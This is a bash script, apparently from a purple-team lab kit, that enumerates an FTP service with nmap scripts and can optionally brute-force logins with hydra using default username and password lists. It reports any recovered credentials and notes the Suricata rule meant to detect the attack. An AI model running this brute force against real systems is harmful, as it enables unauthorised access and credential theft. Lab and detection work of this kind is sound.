#!/usr/bin/env bash
# 14-ftp-enum.sh :: FTP enumeration + optional FTP brute force.
#   nmap NSE (ftp-anon / ftp-syst / ftp-bounce) -> optional hydra FTP brute.
#
#   BRUTE=1     add the hydra password-guessing stage (wordlists/pass.txt)
#   FTP_PORT    override the FTP port (default 21)
#
# Purple mapping: the burst of "530 Login incorrect" answers is detected by
# sid 1000021 in suricata/local.rules (new), and usage trips FTP banners seen
# by the recon pass. Anonymous access is reported straight from ftp-anon.
source "$(dirname "${BASH_SOURCE[0]}")/lib.sh"

BRUTE="${BRUTE:-0}"
FTP_PORT="${FTP_PORT:-21}"

authorize_attack "FTP enumeration${BRUTE:+ + brute force}"
require_iface "${LAB_IFACE}"

OUT="${LOGS_DIR}/ftp-enum-$(timestamp)"
mkdir -p "${OUT}"

hdr "FTP enumeration: ${TARGET_IP}:${FTP_PORT}"

# --- 1) nmap NSE pass ---------------------------------------------------------
if have nmap; then
  info "nmap NSE: ftp-anon, ftp-syst, ftp-bounce"
  nmap -sT -p "${FTP_PORT}" --script ftp-anon,ftp-syst,ftp-bounce \
       -oN "${OUT}/nmap-ftp.txt" "${TARGET_IP}" >/dev/null 2>&1 || true
  if [[ -s "${OUT}/nmap-ftp.txt" ]]; then
    grep -E '^[0-9]+/tcp|Anonymous FTP|Allowed login|SYST|211-| ftp' "${OUT}/nmap-ftp.txt" || true
    ok "full NSE output: ${OUT}/nmap-ftp.txt"
  else
    warn "nmap FTP scripts produced nothing (is FTP running on :${FTP_PORT}?)"
  fi
else
  die "nmap not installed"
fi

# --- 2) optional brute force ---------------------------------------------------
if [[ "${BRUTE}" == "1" ]]; then
  have hydra || die "hydra not installed (rerun without BRUTE=1 for the enum-only pass)"
  WL="${PROJECT_ROOT}/${WORDLIST_SRC}"
  if [[ ! -f "${WL}" ]]; then
    warn "wordlist ${WL} missing, creating default"
    printf 'msfadmin\npassword\n123456\nuser\nroot\n' > "${WL}"
  fi
  USERS="${PROJECT_ROOT}/wordlists/users.txt"
  [[ -f "${USERS}" ]] || printf 'msfadmin\nuser\nroot\nftp\nadmin\nservice\npostgres\n' > "${USERS}"

  hdr "FTP brute force: $(wc -l < "${USERS}") users x $(wc -l < "${WL}") passwords"
  hydra -L "${USERS}" -P "${WL}" -t 4 -f -V \
        -o "${OUT}/hydra-ftp.log" \
        "ftp://${TARGET_IP}:${FTP_PORT}" || warn "hydra exited non-zero (no valid creds?)"

  if grep -qi 'host:.*login:' "${OUT}/hydra-ftp.log" 2>/dev/null; then
    ok "credentials recovered:"
    grep -i 'login:' "${OUT}/hydra-ftp.log"
  else
    warn "no credentials found in this run (try a larger wordlist)"
  fi
else
  info "brute force skipped — rerun with BRUTE=1 to add the hydra stage"
fi

echo
ok "ftp-enum artifacts in ${OUT}/"
echo "${OUT}" > "${LOGS_DIR}/last-ftp-enum-dir"
